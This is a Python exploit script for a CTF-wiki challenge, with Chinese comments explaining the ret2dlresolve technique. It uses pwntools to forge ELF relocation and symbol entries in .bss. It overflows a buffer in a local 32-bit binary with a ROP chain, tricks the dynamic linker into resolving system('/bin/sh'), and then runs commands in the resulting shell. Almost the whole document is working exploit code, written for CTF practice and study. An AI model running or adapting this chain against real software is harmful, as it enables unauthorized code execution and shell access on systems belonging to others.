#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp_ret2dlresolve.py —— 中高级挑战题（CTF-wiki medium-rop: ret2dlresolve）

思路：不泄露 libc，直接骗动态链接器替我们解析 system。

  _dl_runtime_resolve 需要两个参数：
      [esp]   = reloc_arg  （Elf32_Rel 的"下标"，实际是 reloc 偏移量）
      [esp+4] = 符号下标（push 0 由 PLT0 自行完成）
  ld.so 拿 reloc_arg 去 (.rel.plt + reloc_arg) 处读 Elf32_Rel，
  得到 r_offset（写回地址）与 r_info（符号下标 + 重定位类型），
  再顺着符号表找到 st_name，在 strtab 里读出符号名，查表得到 system 的地址，
  写进 r_offset 并跳过去。

  所以只要我们在 .bss 里伪造好
    [fake Elf32_Rel][fake Elf32_Sym][字符串 "system\0"]，
  再调用 PLT0、把 reloc_arg 指向我们的伪造 Rel，就等价于调用 system。
  （这里用 pwntools 的 Ret2dlresolvePayload 自动完成伪造，报告里给出等价手写版）
"""
import sys
from common_rop import *

banner("[7/7] ret2dlresolve —— 伪造 ELF 重定位项，让 ld.so 自己解析 system")

BIN = target("ret2dlresolve")
elf = ELF(BIN, checksec=False)

print(f"[*] 目标二进制 : {BIN}")
print(f"[*] 保护情况   : {elf.checksec()}")
print(f"[*] PIE        : {elf.pie}")

off = pad(elf, "vuln", "read")
print(f"[*] ebp - s    = {hx(off)}，填充 {off + 4} 字节")

# --- 伪造 dlresolve 数据结构 ---------------------------------------------
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
print(f"[*] 伪造数据放在 : {hx(dlresolve.data_addr)}  (.bss)")
print(f"[*] 数据长度     : {len(dlresolve.payload)} 字节")
print(f"[*] reloc_arg    : {hx(dlresolve.reloc_index)}")

# --- 把 ld.so 真正会读的那几个字段解析出来，核对内部数学 -----------------
jmprel = elf.get_section_by_name(".rel.plt").header.sh_addr
symtab = elf.get_section_by_name(".dynsym").header.sh_addr
strtab = elf.get_section_by_name(".dynstr").header.sh_addr
print()
print("[*] 动态链接相关的基址：")
print(f"      .rel.plt (DT_JMPREL) = {hx(jmprel)}")
print(f"      .dynsym              = {hx(symtab)}   (每项 16 字节)")
print(f"      .dynstr              = {hx(strtab)}")

# 从 pwntools 生成的 payload 里按 ld.so 的真实读取路径反推字段
raw = dlresolve.payload
# reloc 的真实位置由 reloc_arg 反推：reloc_addr = jmprel + reloc_arg
rel_off = (jmprel + dlresolve.reloc_index) - dlresolve.data_addr
r_offset = u32(raw[rel_off:rel_off + 4])
r_info = u32(raw[rel_off + 4:rel_off + 8])
sym_index = r_info >> 8

print()
print("[*] 伪造的 Elf32_Rel（8 字节）：")
print(f"      地址     = {hx(dlresolve.data_addr + rel_off)}   (= .rel.plt + reloc_arg)")
print(f"      r_offset = {hx(r_offset)}   (解析结果写回的地址)")
print(f"      r_info   = {hx(r_info)} = (符号下标 {sym_index} << 8) | 7(R_386_JUMP_SLOT)")

sym_addr = symtab + sym_index * 16
sym_off = sym_addr - dlresolve.data_addr
st_name = u32(raw[sym_off:sym_off + 4])
print()
print("[*] 伪造的 Elf32_Sym（16 字节）：")
print(f"      地址     = {hx(sym_addr)}   (= .dynsym + {sym_index} * 16)")
print(f"      st_name  = {hx(st_name)}   (相对 .dynstr 的偏移)")
print(f"      st_info  = {hx(raw[sym_off + 12])}, st_shndx = {hx(raw[sym_off + 15])}")

name_addr = strtab + st_name
name_off = name_addr - dlresolve.data_addr
sym_name = raw[name_off:name_off + 16].split(b"\x00")[0]
print(f"      符号名   = {sym_name!r}")
print()
print(f"[*] 一致性校验：reloc_arg = {hx(dlresolve.data_addr + rel_off)} - {hx(jmprel)} = "
      f"{hx(dlresolve.data_addr + rel_off - jmprel)}   "
      f"(pwntools 给出 {hx(dlresolve.reloc_index)})")


rop = ROP(elf)
rop.read(0, dlresolve.data_addr)      # 先把伪造数据读进 .bss
rop.ret2dlresolve(dlresolve)          # 再走 PLT0 触发解析
raw_rop = rop.chain()

print("[*] ROP 链 :")
for line in rop.dump().splitlines():
    print("    " + line)

payload = b"A" * (off + 4) + raw_rop
print(f"[*] 第一阶段 payload 长度 = {len(payload)}")

io = process(BIN)
io.recvuntil(b"payload: ")
io.send(payload)
time.sleep(0.3)
io.send(dlresolve.payload)            # 第二阶段：伪造的数据结构
time.sleep(0.4)
io.sendline(b"echo === PWNED ===; id; pwd")
time.sleep(0.6)
print(io.recvrepeat(2.0).decode("utf-8", "replace"))

interactive_or_exit(io, sys.argv)
